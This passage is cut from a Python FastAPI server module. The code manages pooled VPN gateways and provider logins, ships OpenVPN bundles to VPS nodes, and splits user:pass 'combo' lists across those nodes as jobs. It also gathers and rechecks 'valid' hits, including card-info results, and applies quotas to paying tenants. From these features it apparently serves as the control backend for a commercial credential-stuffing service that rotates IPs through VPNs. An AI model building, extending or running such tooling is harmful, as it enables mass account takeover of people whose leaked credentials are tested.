                        errors.append(f"{g['url']}: /status HTTP {sc}")
                        continue
                    for ls in st.get("leases") or []:
                        tid = str(ls.get("lease_id") or "").strip()
                        if not tid:
                            continue
                        if scope == "proxy" and tid not in hybrid_lids:
                            continue
                        code, res = _gw_req(g["url"], g["token"], "POST", "/release", {"lease_id": tid})
                        if code == 200 and isinstance(res, dict) and res.get("ok"):
                            released_leases.append(tid)
                            released_slots += int(res.get("released") or 0)
                        elif code != 404:
                            failed_lids.add(tid)
                            err = res.get("error", f"HTTP {code}") if isinstance(res, dict) else f"HTTP {code}"
                            errors.append(f"{tid[:8]}: {err}")
                if not released_leases and errors and len(pool) == 1:
                    raise RuntimeError(errors[0])
            else:
                ordered = sorted(pool, key=lambda g: 0 if g["url"] == known_gw else 1)
                found_ok = False
                last_err = ""
                for g in ordered:
                    code, res = _gw_req(g["url"], g["token"], "POST", "/release", {"lease_id": lid})
                    if code == 200 and isinstance(res, dict) and res.get("ok"):
                        released_leases.append(lid)
                        released_slots += int(res.get("released") or 0)
                        found_ok = True
                        break
                    if code != 404:
                        last_err = res.get("error", f"HTTP {code}") if isinstance(res, dict) else f"HTTP {code}"
                if not found_ok:
                    if last_err:
                        errors.append(f"{lid[:8]}: {last_err}")
                    else:
                        raise KeyError(f"Unknown lease: {lid}")
            return {
                "ok": not errors or bool(released_leases),
                "released_leases": released_leases,
                "released_slots": released_slots,
                "errors": errors,
            }

        try:
            res_rel = await asyncio.to_thread(_release_sync)
        except KeyError as ke:
            async with broker_lock:
                orphan_rec = _pop_broker_lease_locked(lid)
                if orphan_rec is not None:
                    _save_broker_leases_locked()
            if orphan_rec is not None:
                return {"ok": True, "released_leases": [lid], "released_slots": int(orphan_rec.get("count") or 0), "errors": []}
            raise HTTPException(status_code=404, detail=str(ke)) from ke
        except Exception as exc:
            if not body.all:
                raise HTTPException(status_code=502, detail=str(exc)[:160]) from exc
            res_rel = {"ok": False, "released_leases": [], "released_slots": 0, "errors": [str(exc)[:160]]}
        if res_rel.get("released_leases") or body.all:
            async with broker_lock:
                changed = False
                for rlid in res_rel.get("released_leases") or []:
                    if _pop_broker_lease_locked(rlid) is not None:
                        changed = True
                if body.all:
                    for dl in [k for k, v in active_broker_leases.items() if k not in failed_lids and _scope_match(k, v)]:
                        drec = _pop_broker_lease_locked(dl)
                        if dl not in res_rel["released_leases"]:
                            res_rel["released_leases"].append(dl)
                            res_rel["released_slots"] += int((drec or {}).get("count") or 0)
                        changed = True
                    if res_rel["released_leases"]:
                        res_rel["ok"] = True
                if changed:
                    _save_broker_leases_locked()
        return res_rel

    def _require_gw_pool_targets(gateway_url: str = "", *, single: bool = False) -> list[dict[str, str]]:
        pool = _resolve_gw_pool()
        if not pool:
            raise HTTPException(status_code=400, detail="Gateway not configured")
        tu = (gateway_url or "").strip().rstrip("/")
        if tu:
            target = next((g for g in pool if g["url"].rstrip("/") == tu), None)
            if target is None:
                raise HTTPException(status_code=404, detail="Gateway not found in pool")
            return [target]
        return [pool[0]] if single else pool

    def _gw_err_detail(res: object, sc: int, fallback: str) -> str:
        if isinstance(res, dict):
            return str(res.get("error") or res.get("detail") or fallback)
        return fallback

    async def _call_gw_target(
        g: dict[str, str],
        method: str,
        path: str,
        payload: dict | None = None,
        *,
        timeout_s: float = 10.0,
        retries: int = 1,
    ) -> tuple[int, dict]:
        try:
            return await _gw_http_call(
                method,
                path,
                payload,
                timeout_s=timeout_s,
                retries=retries,
                gw_url_override=g["url"],
                gw_tok_override=g["token"],
            )
        except HTTPException:
            raise
        except Exception as exc:
            raise HTTPException(status_code=502, detail=f"Gateway unreachable: {str(exc)[:120]}") from exc

    async def _invalidate_gw_cap_cache(max_slots: int | None = None) -> None:
        async with broker_lock:
            if max_slots is not None and max_slots > 0:
                _gw_cap_cache["max_slots"] = float(max_slots)
            _gw_cap_cache["updated_at"] = 0.0

    @app.get("/api/v1/vpn/gateway/auths", dependencies=[Depends(require_owner_auth)])
    async def get_vpn_gateway_auths():
        pool = _require_gw_pool_targets()
        multi = len(pool) > 1
        if not multi:
            sc, data = await _call_gw_target(pool[0], "GET", "/auths", None, timeout_s=10.0, retries=1)
            if sc >= 500 or not isinstance(data, dict):
                raise HTTPException(status_code=502, detail=_gw_err_detail(data, sc, f"Gateway unreachable ({sc})"))
            if sc != 200:
                raise HTTPException(status_code=sc, detail=_gw_err_detail(data, sc, f"Gateway error ({sc})"))
            return {"ok": True, "gateway_url": pool[0]["url"], "multi": False, "auths": list(data.get("auths") or [])}

        async def _one_auths(g: dict[str, str]) -> tuple[dict[str, str], int, dict]:
            try:
                sc, data = await _call_gw_target(g, "GET", "/auths", None, timeout_s=10.0, retries=1)
                return g, sc, data if isinstance(data, dict) else {}
            except HTTPException as he:
                return g, int(he.status_code), {"ok": False, "error": str(he.detail)}

        results = await asyncio.gather(*(_one_auths(g) for g in pool))
        combined: list[dict] = []
        errors: list[str] = []
        any_ok = False
        for g, sc, data in results:
            if 200 <= sc < 300 and isinstance(data, dict) and data.get("ok", True):
                any_ok = True
                for item in data.get("auths") or []:
                    if isinstance(item, dict):
                        row = dict(item)
                        row["gateway_url"] = g["url"]
                        combined.append(row)
            else:
                errors.append(f"{g['url']}: {_gw_err_detail(data, sc, f'HTTP {sc}')}")
        if not any_ok:
            raise HTTPException(status_code=502, detail=errors[0] if errors else "Gateway unreachable")
        return {"ok": True, "gateway_url": pool[0]["url"], "multi": True, "auths": combined, "errors": errors}

    async def _post_gw_auth_action(
        g: dict[str, str],
        path: str,
        payload: dict,
        *,
        timeout_s: float,
    ) -> dict:
        sc, res = await _call_gw_target(g, "POST", path, payload, timeout_s=timeout_s, retries=0)
        if sc in (400, 404, 409, 422):
            raise HTTPException(status_code=sc, detail=_gw_err_detail(res, sc, f"Gateway error ({sc})"))
        if sc >= 500 or not (200 <= sc < 300) or not (isinstance(res, dict) and res.get("ok", True)):
            raise HTTPException(status_code=502 if sc >= 500 or sc < 200 else sc, detail=_gw_err_detail(res, sc, f"Gateway error ({sc})"))
        if isinstance(res, dict) and res.get("max_slots"):
            await _invalidate_gw_cap_cache(int(res["max_slots"]))
        else:
            await _invalidate_gw_cap_cache()
        return {**res, "ok": True, "gateway_url": g["url"]}

    _GW_PROV_ALIASES = {
        "nordvpn": "nord", "protonvpn": "proton", "piavpn": "pia", "surfsharkvpn": "surfshark",
        "expressvpn": "express", "cyberghostvpn": "cyberghost", "hmavpn": "hma",
    }

    @app.post("/api/v1/vpn/gateway/auths/add", dependencies=[Depends(require_owner_auth)])
    async def add_vpn_gateway_auth(body: GatewayAuthAddBody):
        raw_prov = (body.provider or "").strip().lower()
        prov = _GW_PROV_ALIASES.get(raw_prov, raw_prov)
        if not re.match(r"^[a-z0-9][a-z0-9_-]{1,20}$", prov):
            raise HTTPException(status_code=400, detail="Invalid provider")
        user = (body.username or "").strip()
        pw = (body.password or "").strip()
        if not user or not pw or any(ord(c) < 32 or ord(c) == 127 for c in user + pw):
            raise HTTPException(status_code=400, detail="Single-line username and password required")
        ovpn_zip_b64 = (body.ovpn_zip_b64 or "").strip()
        if ovpn_zip_b64:
            if len(ovpn_zip_b64) > 22_000_000:
                raise HTTPException(status_code=400, detail="ovpn_zip_b64 too large")
            try:
                raw_zip = base64.b64decode(ovpn_zip_b64, validate=True)
            except (binascii.Error, ValueError) as exc:
                raise HTTPException(status_code=400, detail="Invalid base64 in ovpn_zip_b64") from exc
            if len(raw_zip) > 16 * 1024 * 1024:
                raise HTTPException(status_code=400, detail="Decoded zip exceeds 16MB")
        ovpn_files: list[dict[str, str]] = []
        if body.ovpn_files:
            tot_sz = 0
            for entry in body.ovpn_files:
                if not isinstance(entry, dict):
                    raise HTTPException(status_code=400, detail="Invalid ovpn_files entry")
                fname = str(entry.get("name") or "").strip()
                content = entry.get("content")
                if not fname or "/" in fname or "\\" in fname or ".." in fname or any(ord(c) < 32 for c in fname) or not isinstance(content, str):
                    raise HTTPException(status_code=400, detail="Invalid ovpn_files entry")
                tot_sz += len(content.encode("utf-8", errors="ignore"))
                if tot_sz > 16 * 1024 * 1024:
                    raise HTTPException(status_code=400, detail="ovpn_files total size exceeds 16MB")
                ovpn_files.append({"name": fname, "content": content})

        g = _require_gw_pool_targets(body.gateway_url, single=True)[0]
        gw_payload: dict[str, object] = {
            "provider": prov,
            "username": user,
            "password": pw,
            "expire_days": float(body.expire_days or 0.0),
        }
        if ovpn_zip_b64:
            gw_payload["ovpn_zip_b64"] = ovpn_zip_b64
        if ovpn_files:
            gw_payload["ovpn_files"] = ovpn_files
        return await _post_gw_auth_action(g, "/auths/add", gw_payload, timeout_s=35.0)

    @app.post("/api/v1/vpn/gateway/auths/check", dependencies=[Depends(require_owner_auth)])
    async def check_vpn_gateway_auths(body: GatewayAuthCheckBody | None = None):
        gw_url_arg = body.gateway_url if body else ""
        force = bool(body.force if body else True)
        targets = _require_gw_pool_targets(gw_url_arg)
        multi = len(targets) > 1

        async def _one_check(g: dict[str, str]) -> tuple[dict[str, str], int, dict]:
            try:
                sc, res = await _call_gw_target(g, "POST", "/auths/check", {"force": force}, timeout_s=60.0, retries=0)
                return g, sc, res if isinstance(res, dict) else {}
            except HTTPException as he:
                return g, int(he.status_code), {"ok": False, "error": str(he.detail)}

        results = await asyncio.gather(*(_one_check(g) for g in targets))
        checked: list = []
        removed: list = []
        errors: list[str] = []
        any_ok = False
        max_slots = 0
        for g, sc, res in results:
            if 200 <= sc < 300 and isinstance(res, dict) and res.get("ok", True):
                any_ok = True
                max_slots += int(res.get("max_slots") or 0)
                for item in res.get("checked") or []:
                    checked.append({**item, "gateway_url": g["url"]} if multi and isinstance(item, dict) else item)
                for item in res.get("removed") or []:
                    removed.append({**item, "gateway_url": g["url"]} if multi and isinstance(item, dict) else item)
            else:
                errors.append(f"{g['url']}: {_gw_err_detail(res, sc, f'HTTP {sc}')}")
        if not any_ok:
            raise HTTPException(status_code=502, detail=errors[0] if errors else "Gateway unreachable")
        await _invalidate_gw_cap_cache(max_slots if max_slots > 0 else None)
        out = {"ok": True, "checked": checked, "removed": removed, "max_slots": max_slots}
        if errors:
            out["errors"] = errors
        return out

    @app.post("/api/v1/vpn/gateway/auths/remove", dependencies=[Depends(require_owner_auth)])
    async def remove_vpn_gateway_auth(body: GatewayAuthRemoveBody):
        name = (body.name or "").strip()
        if not name or "/" in name or "\\" in name or ".." in name or any(ord(c) < 32 or ord(c) == 127 for c in name):
            raise HTTPException(status_code=400, detail="Invalid auth name")
        g = _require_gw_pool_targets(body.gateway_url, single=True)[0]
        return await _post_gw_auth_action(g, "/auths/remove", {"name": name}, timeout_s=15.0)

    @app.get("/api/v1/vpn/pool", dependencies=[Depends(require_owner_auth)])
    async def get_vpn_pool():
        pool = scan_vpn_folders(resolved_repo)
        return {
            "folders": {k: {"count": len(v["ovpns"]), "has_auth": bool(v["auth"])} for k, v in pool.items()},
            "total": sum(len(v["ovpns"]) for v in pool.values()),
        }

    async def _distribute_vpn_shards(vps_ids: list[str], folders: list[str] | None, sync_now: bool) -> dict:
        nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
        by_id = {n["vps_id"]: n for n in nodes}
        unknown = [vid for vid in vps_ids if vid not in by_id]
        if unknown:
            raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
        busy = [
            vid for vid in vps_ids
            if by_id.get(vid, {}).get("effective_state") in ("RUNNING", "STARTING", "ROTATING")
        ]
        if busy:
            raise HTTPException(
                status_code=409,
                detail={"message": "Cannot distribute VPN to running nodes", "busy_nodes": busy},
            )
        try:
            pool = scan_vpn_folders(resolved_repo, folders or None)
        except ValueError as ve:
            raise HTTPException(status_code=400, detail=str(ve))
        if not pool:
            raise HTTPException(status_code=400, detail="No .ovpn folders found")
        shards = interleave_and_shard(pool, vps_ids)
        vpn_dir = os.path.join(base_data, "vpn_pool")
        os.makedirs(vpn_dir, exist_ok=True)
        counts: dict[str, int] = {}
        for vid, entries in shards.items():
            bundle = await asyncio.to_thread(build_vpn_tarball, entries)
            with open(os.path.join(vpn_dir, f"{vid}.tar.gz"), "wb") as f:
                f.write(bundle)
            counts[vid] = len(entries)
            if sync_now:
                await _push_command_to_node(vid, "SYNC_VPN", {})
        return {"ok": True, "distributed": counts}

    @app.post("/api/v1/vpn/distribute", dependencies=[Depends(require_owner_auth)])
    async def distribute_vpn(body: VpnDistributeBody):
        return await _distribute_vpn_shards(body.vps_ids, body.folders, body.sync_now)

    @app.get("/api/v1/agent/vpn-bundle/{target_vps_id}")
    async def download_vpn_bundle(target_vps_id: str, vps_id: str = Depends(require_agent_auth)):
        if target_vps_id != vps_id:
            raise HTTPException(status_code=403, detail="Forbidden")
        agent_owner = await db.get_node_owner(vps_id) or resolved_user
        owner_rec = await db.get_user(agent_owner)
        if not (owner_rec and str(owner_rec.get("role") or "") == "owner") and agent_owner != resolved_user:
            raise HTTPException(status_code=403, detail="Owner node required for VPN bundle")
        fp = os.path.join(base_data, "vpn_pool", f"{vps_id}.tar.gz")
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="VPN bundle not prepared for this VPS")
        return FileResponse(fp, media_type="application/gzip")

    def _safe_txt_filename(raw: str, *, allow_add_ext: bool = False, sanitize_upload: bool = False) -> str:
        s = (raw or "").strip()
        if sanitize_upload:
            base = os.path.basename(s.replace("\\", "/"))
            stem_raw, ext_raw = os.path.splitext(base)
            stem = re.sub(r"[^A-Za-z0-9._-]+", "_", stem_raw).strip("._-") or "upload"
            s = f"{stem[:110]}.txt"
        if not s or "/" in s or "\\" in s or ".." in s or "\x00" in s or s.startswith("."):
            raise HTTPException(status_code=422, detail=f"Invalid filename: {raw!r}")
        if allow_add_ext and not s.lower().endswith(".txt"):
            s = f"{s}.txt"
        if len(s) > 120 or not s.lower().endswith(".txt") or not re.match(r"^[A-Za-z0-9][A-Za-z0-9._-]{0,119}\Z", s):
            raise HTTPException(status_code=422, detail=f"Invalid .txt filename: {raw!r}")
        return s

    def _safe_files_subdir_path(
        self_subdir: str, filename: str, *, allow_add_ext: bool = False, sanitize_upload: bool = False, owner_user: str | None = None
    ) -> tuple[str, str]:
        name = _safe_txt_filename(filename, allow_add_ext=allow_add_ext, sanitize_upload=sanitize_upload)
        root = _tenant_subdir(owner_user, self_subdir)
        os.makedirs(root, exist_ok=True)
        if os.path.islink(root):
            raise HTTPException(status_code=500, detail="Storage directory symlink disallowed")
        fp = os.path.join(root, name)
        if os.path.islink(fp):
            raise HTTPException(status_code=422, detail="Symlink file disallowed")
        real_root = os.path.realpath(root)
        real_fp = os.path.realpath(fp)
        if os.path.commonpath([real_root, real_fp]) != real_root or real_fp == real_root:
            raise HTTPException(status_code=422, detail="Path escapes storage directory")
        return name, fp

    @staticmethod
    def _write_bytes_atomic(path: str, raw: bytes) -> None:
        os.makedirs(os.path.dirname(path), exist_ok=True)
        fd, tmp = tempfile.mkstemp(dir=os.path.dirname(path), prefix=".tmp_")
        try:
            with os.fdopen(fd, "wb") as f:
                f.write(raw)
            os.replace(tmp, path)
        finally:
            if os.path.exists(tmp):
                with contextlib.suppress(OSError):
                    os.unlink(tmp)

    @staticmethod
    async def _read_upload_limited(upload: UploadFile, max_bytes: int = 100 * 1024 * 1024) -> bytes:
        chunks: list[bytes] = []
        total = 0
        while True:
            blk = await upload.read(65536)
            if not blk:
                break
            total += len(blk)
            if total > max_bytes:
                raise HTTPException(status_code=413, detail=f"Upload exceeds {max_bytes // (1024 * 1024)}MB limit")
            chunks.append(blk)
        return b"".join(chunks)

    def _unique_library_txt(self_stem_hint: str, explicit_name: str = "", *, owner_user: str | None = None) -> tuple[str, str]:
        if explicit_name.strip():
            return _safe_files_subdir_path("files", explicit_name, allow_add_ext=True, owner_user=owner_user)
        ts = time.strftime("%Y%m%d_%H%M%S", time.gmtime())
        clean_stem = re.sub(r"[^A-Za-z0-9._-]+", "_", self_stem_hint).strip("._-")[:50] or "combo"
        cand = f"{clean_stem}_{ts}.txt"
        name, fp = _safe_files_subdir_path("files", cand, owner_user=owner_user)
        if os.path.exists(fp):
            cand = f"{clean_stem}_{ts}_{secrets.token_hex(2)}.txt"
            name, fp = _safe_files_subdir_path("files", cand, owner_user=owner_user)
        return name, fp

    def _make_staged_name(raw_name: str) -> str:
        stem = re.sub(r"[^A-Za-z0-9._-]+", "_", os.path.splitext(os.path.basename(raw_name))[0]).strip("._-")[:64] or "f"
        return _safe_txt_filename(f"{int(time.time())}_{secrets.token_hex(4)}_{stem}.txt")

    def _cleanup_old_staged(max_age_s: float = 86400.0, owner_user: str | None = None) -> None:
        sdir = _tenant_subdir(owner_user, "staged_uploads")
        if not os.path.isdir(sdir):
            return
        cutoff = time.time() - max_age_s
        for fn in os.listdir(sdir):
            fp = os.path.join(sdir, fn)
            with contextlib.suppress(OSError):
                if os.path.isfile(fp) and os.path.getmtime(fp) < cutoff:
                    os.remove(fp)

    async def _dispatch_job_internal(body: JobDispatchBody, *, owner_user: str | None = None, user: dict | None = None) -> dict:
        dedup_ids = list(dict.fromkeys(body.vps_ids))
        if not dedup_ids:
            raise HTTPException(status_code=400, detail="No VPS selected")
        validated_args = _validate_checker_args(body.args)
        if user is not None:
            matched_nodes = await _assert_vps_access(user, dedup_ids)
            by_id = {n["vps_id"]: n for n in matched_nodes}
            eff_owner = _tenant_of(user)
        else:
            nodes, _ = await db.list_nodes(offline_after_s=offline_s, stall_after_s=stall_s)
            by_id = {n["vps_id"]: n for n in nodes}
            unknown = [vid for vid in dedup_ids if vid not in by_id]
            if unknown:
                raise HTTPException(status_code=404, detail=f"Unknown VPS IDs: {', '.join(unknown)}")
            eff_owner = owner_user or str(by_id[dedup_ids[0]].get("owner_user") or resolved_user)

        local_path = (body.local_combo_path or "").strip().replace("\\", "/")
        if local_path:
            if (
                local_path.startswith(("/", "~"))
                or bool(re.match(r"^[A-Za-z]:", local_path))
                or ".." in local_path.split("/")
                or any(c in local_path for c in ("\n", "\r", "\x00"))
                or not local_path.startswith("input/")
                or not local_path.lower().endswith(".txt")
            ):
                raise HTTPException(status_code=400, detail="Invalid local_combo_path")
            assignments = {vid: [local_path] for vid in dedup_ids}
            eff_mode = "local"
        elif body.mode == "per_vps":
            assignments = assign_per_vps({vid: body.per_vps_combos.get(vid, "") for vid in dedup_ids})
            if not any(assignments.get(vid) for vid in dedup_ids):
                raise HTTPException(status_code=400, detail="Per-VPS combo inputs are empty")
            eff_mode = body.mode
        else:
            lines = clean_combos(body.combo_text)
            if not lines:
                raise HTTPException(status_code=400, detail="Combo list is empty")
            weights = {
                vid: (1 if body.split_strategy == "even" else int((by_id.get(vid) or {}).get("default_workers") or 3))
                for vid in dedup_ids
            }
            assignments = split_combos(lines, weights)
            eff_mode = body.mode

        if body.distribute_vpn:
            if user is not None and not _is_owner(user):
                raise HTTPException(status_code=403, detail="Owner access required to distribute OpenVPN bundles")
            await _distribute_vpn_shards(dedup_ids, body.vpn_folders, sync_now=False)

        is_vip_caller = user is not None and not _is_owner(user)
        vip_byop = False
        if is_vip_caller:
            vp_cfg_j = await db.get_user_proxy_cfg(_tenant_of(user))
            vip_byop = bool(vp_cfg_j.get("proxies"))
        has_w_arg = any(a in ("--workers", "-w") or a.startswith(("--workers=", "-w=")) for a in validated_args)
        has_t_arg = any(a == "--tabs" or a.startswith("--tabs=") for a in validated_args)
        has_b_arg = any(a == "--browsers" or a.startswith("--browsers=") for a in validated_args)
        eff_two_tab = body.two_tab

        w_raw = str(body.workers or "auto").strip().lower()
        eff_w_chk = 0
        if w_raw in ("0", "auto", ""):
            if is_vip_caller and not has_w_arg:
                w_val = "8" if vip_byop else "4"
                eff_w_chk = int(w_val)
            else:
                w_val = "auto"
        else:
            if not w_raw.isdigit() or not (1 <= int(w_raw) <= 30):
                raise HTTPException(status_code=400, detail="workers must be 'auto' or 1..30")
            w_val = str(int(w_raw))
            eff_w_chk = int(w_val)
        if is_vip_caller:
            if not has_t_arg:
                validated_args = [*validated_args, "--tabs", "1" if vip_byop else "2"]
                if eff_two_tab is None:
                    eff_two_tab = False if vip_byop else True
            if not has_b_arg:
                validated_args = [*validated_args, "--browsers", "8" if vip_byop else "4"]
        arg_w_chk = _extract_workers_from_args(validated_args)
        if arg_w_chk is not None:
            eff_w_chk = max(eff_w_chk, arg_w_chk)
        if is_vip_caller:
            if vip_byop:
                max_vps_j = int(user.get("max_vps") or 0)
                if len(dedup_ids) > max_vps_j:
                    raise HTTPException(
                        status_code=403,
                        detail=f"Requested VPS ({len(dedup_ids)}) exceed VPS quota ({max_vps_j})",
                    )
                if eff_w_chk > 16:
                    raise HTTPException(
                        status_code=403,
                        detail=f"BYOP per-VPS workers ({eff_w_chk}) exceed max 16",
                    )
            elif eff_w_chk > 0:
                max_vpn_slots = int(user.get("max_vpn_slots") or 0)
                req_w = eff_w_chk * max(1, len(dedup_ids))
                if req_w > max_vpn_slots:
                    raise HTTPException(
                        status_code=403,
                        detail=f"Requested workers ({req_w}) exceed VPN slot quota ({max_vpn_slots})",
                    )
        stem_src = body.output_name_override or body.filename or (os.path.basename(local_path) if local_path else "")
        stem = re.sub(r"[^A-Za-z0-9._-]+", "_", os.path.splitext(stem_src)[0]).strip("._-")[:40]
        pfx = stem[:24] if (stem and stem[0].isalnum() and not stem.startswith("manual_")) else "job"
        job_id = f"{pfx}_{int(time.time())}_{secrets.token_hex(3)}"
        assigned_vps = [vid for vid in dedup_ids if assignments.get(vid)]
        # Mark prior single-node/fully-covered RUNNING jobs as STOPPED cleanly when superseded by a new dispatch.
        assigned_set = set(assigned_vps)
        for pj in await db.list_jobs(limit=50, owner_user=eff_owner):
            if pj.get("status") == "RUNNING":
                pj_vps = set(pj.get("vps_ids") or [])
                if pj_vps and pj_vps.issubset(assigned_set):
                    await db.set_job_status(pj["job_id"], "STOPPED")
        await db.create_job(
            job_id,
            eff_mode,
            {
                "vps_ids": assigned_vps,
                "args": validated_args,
                "workers": w_val,
                "two_tab": eff_two_tab,
                "filename": stem,
                "per_vps_filenames": dict(body.per_vps_filenames) if body.per_vps_filenames else {},
                "local_combo_path": local_path,
            },
            owner_user=eff_owner,
        )
        job_dir = os.path.join(_tenant_subdir(eff_owner, "jobs"), job_id)
        os.makedirs(job_dir, exist_ok=True)
        queued = []
        has_w_arg = any(a in ("--workers", "-w") or a.startswith(("--workers=", "-w=")) for a in validated_args)
        has_tt_arg = any(a in ("--two-tab", "--no-two-tab") for a in validated_args)
        for vid in dedup_ids:
            chunk = assignments.get(vid) or []
            if not chunk:
                continue
            await db.expire_unacked_commands(vid)
            args_list = list(validated_args)
            if not has_w_arg:
                args_list.extend(["--workers", w_val])
            if not has_tt_arg and eff_two_tab is not None:
                args_list.append("--two-tab" if eff_two_tab else "--no-two-tab")
            if local_path:
                start_payload = {
                    "job_id": job_id,
                    "output_name": stem,
                    "local_combo_path": local_path,
                    "sync_vpn": bool(body.distribute_vpn),
                    "args": args_list,
                }
            else:
                with open(os.path.join(job_dir, f"{vid}.txt"), "w", encoding="utf-8") as f:
                    f.write("\n".join(chunk) + "\n")
                vid_fn = str(body.per_vps_filenames.get(vid) or "").strip()
                vid_stem = re.sub(r"[^A-Za-z0-9._-]+", "_", os.path.splitext(vid_fn)[0]).strip("._-")[:40] if vid_fn else ""
                start_payload = {
                    "job_id": job_id,
                    "output_name": vid_stem or stem,
                    "combo_url": f"/api/v1/agent/combo/{job_id}/{vid}",
                    "sync_vpn": bool(body.distribute_vpn),
                    "args": args_list,
                }
            cmd = await _push_command_to_node(vid, "START", start_payload)
            queued.append(cmd)
        return {"ok": True, "job_id": job_id, "queued": queued}

    @app.post("/api/v1/jobs/dispatch")
    async def dispatch_job(body: JobDispatchBody, user: dict = Depends(require_ui_auth)):
        return await _dispatch_job_internal(body, owner_user=_tenant_of(user), user=user)

    async def _recheck_extract_save_run(
        raw_lines: list[str],
        *,
        fname_hint: str,
        stem_hint: str,
        body: RecheckValidBody,
        user: dict,
    ) -> dict:
        eff_owner = _tenant_of(user)
        withdrawn = await db.list_withdrawn_keys(owner_user=eff_owner)
        combos = [c for c in extract_recheck_combos(raw_lines, fname=fname_hint) if _norm_key(c) not in withdrawn]
        if not combos:
            raise HTTPException(status_code=400, detail="No checkable user:pass combos found")
        if body.run_now:
            _validate_checker_args(body.args)
            req_targets = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in (body.target_vps_ids or body.vps_ids)))
            if req_targets:
                await _assert_vps_access(user, req_targets)
                targets = req_targets
            else:
                nodes, _ = await _list_nodes_live(owner_user=_list_scope_owner(user))
                targets = [n["vps_id"] for n in nodes if n.get("effective_state") != "OFFLINE"]
            if not targets:
                raise HTTPException(status_code=400, detail="No target/online VPS available to run recheck")
        else:
            targets = []
        save_name, save_fp = _unique_library_txt(stem_hint, body.save_name, owner_user=eff_owner)
        await asyncio.to_thread(_write_bytes_atomic, save_fp, ("\n".join(combos) + "\n").encode("utf-8"))
        job_res = None
        if body.run_now:
            short_hint = re.sub(r"[^A-Za-z0-9_]+", "_", stem_hint).strip("_")[:14] or "valid"
            out_override = f"rc_{short_hint}_{time.strftime('%m%d_%H%M%S', time.gmtime())}_{secrets.token_hex(2)}"[:38]
            job_res = await _dispatch_job_internal(
                JobDispatchBody(
                    vps_ids=targets,
                    mode="split",
                    split_strategy=body.split_strategy,
                    combo_text="\n".join(combos),
                    args=body.args,
                    workers=body.workers,
                    two_tab=body.two_tab,
                    filename=save_name,
                    output_name_override=out_override,
                    distribute_vpn=body.distribute_vpn,
                    vpn_folders=body.vpn_folders,
                ),
                owner_user=eff_owner,
                user=user,
            )
        return {
            "ok": True,
            "count": len(combos),
            "filename": save_name,
            "preview": combos[:25],
            "job": job_res,
        }

    @app.post("/api/v1/results/recheck-valid")
    async def recheck_all_valid(body: RecheckValidBody, user: dict = Depends(require_ui_auth)):
        _, folders, folder_lines, folder_cards = await _collect_merged_outputs(body.vps_ids or None, owner_user=_list_scope_owner(user))
        line_hits: list[str] = []
        card_hits: list[str] = []
        for fd in folders:
            fl = folder_lines.get(fd) or {}
            fc = folder_cards.get(fd) or {}
            if fl.get("hit_valid.txt"):
                line_hits.extend(fl["hit_valid.txt"])
            if fc.get("full_info_upas_valid.txt"):
                card_hits.extend(_extract_upas_from_cards(fc["full_info_upas_valid.txt"]))
        merged_raw = extract_recheck_combos(line_hits, fname="hit_valid.txt") + extract_recheck_combos(card_hits, fname="upas")
        return await _recheck_extract_save_run(
            merged_raw,
            fname_hint="upas",
            stem_hint="recheck_valid",
            body=body,
            user=user,
        )

    @app.get("/api/v1/files/server")
    async def list_server_files(user: dict = Depends(require_ui_auth)):
        fdir = _tenant_subdir(_tenant_of(user), "files")

        def _scan() -> list[dict]:
            if not os.path.isdir(fdir):
                return []
            items: list[dict] = []
            for fn in os.listdir(fdir):
                if not fn.lower().endswith(".txt") or fn.startswith("."):
                    continue
                fp = os.path.join(fdir, fn)
                if not os.path.isfile(fp) or os.path.islink(fp):
                    continue
                with contextlib.suppress(OSError):
                    st = os.stat(fp)
                    lc = 0
                    with open(fp, "rb") as f:
                        last_b = b""
                        while True:
                            blk = f.read(65536)
                            if not blk:
                                break
                            lc += blk.count(b"\n")
                            last_b = blk[-1:]
                        if st.st_size > 0 and last_b != b"\n":
                            lc += 1
                    items.append({"name": fn, "size": st.st_size, "lines": lc, "mtime": int(st.st_mtime)})
            items.sort(key=lambda x: (-x["mtime"], x["name"]))
            return items

        return {"files": await asyncio.to_thread(_scan)}

    def _enforce_tenant_quota(owner_user: str, incoming_bytes: int) -> None:
        if owner_user == resolved_user:
            return
        max_quota = 500 * 1024 * 1024
        used = 0
        for sd in ("files", "staged_uploads"):
            dpath = _tenant_subdir(owner_user, sd)
            if not os.path.isdir(dpath):
                continue
            with contextlib.suppress(OSError):
                for ent in os.scandir(dpath):
                    if ent.is_file():
                        used += ent.stat().st_size
        if used + incoming_bytes > max_quota:
            raise HTTPException(status_code=413, detail="Tenant storage quota (500 MB) exceeded")

    @app.post("/api/v1/files/server/upload")
    async def upload_server_file(file: UploadFile = File(...), name: str = Form(default=""), user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        raw = await _read_upload_limited(file)
        if not _is_owner(user):
            await asyncio.to_thread(_enforce_tenant_quota, eff_owner, len(raw))
        clean_name = name.strip()
        fname, fp = _safe_files_subdir_path(
            "files",
            clean_name or (file.filename or "upload.txt").strip() or "upload.txt",
            allow_add_ext=bool(clean_name),
            sanitize_upload=not bool(clean_name),
            owner_user=eff_owner,
        )
        await asyncio.to_thread(_write_bytes_atomic, fp, raw)
        lines = sum(1 for ln in raw.decode("utf-8", errors="ignore").splitlines() if ln.strip())
        return {"ok": True, "filename": fname, "size": len(raw), "lines": lines}

    @app.post("/api/v1/files/server/save")
    async def save_server_file(body: ServerFileSaveBody, user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        fname, fp = _safe_files_subdir_path("files", body.filename, allow_add_ext=True, owner_user=eff_owner)
        if not body.overwrite and os.path.exists(fp):
            raise HTTPException(status_code=409, detail="File already exists")
        raw = (body.content or "").encode("utf-8")
        if len(raw) > 100 * 1024 * 1024:
            raise HTTPException(status_code=413, detail="Content exceeds 100MB limit")
        if not _is_owner(user):
            await asyncio.to_thread(_enforce_tenant_quota, eff_owner, len(raw))
        await asyncio.to_thread(_write_bytes_atomic, fp, raw)
        lines = sum(1 for ln in body.content.splitlines() if ln.strip())
        return {"ok": True, "filename": fname, "size": len(raw), "lines": lines}

    @app.get("/api/v1/files/server/{filename}/content")
    async def read_server_file_content(filename: str, limit: int = Query(default=524288, ge=1024, le=2097152), user: dict = Depends(require_ui_auth)):
        fname, fp = _safe_files_subdir_path("files", filename, owner_user=_tenant_of(user))
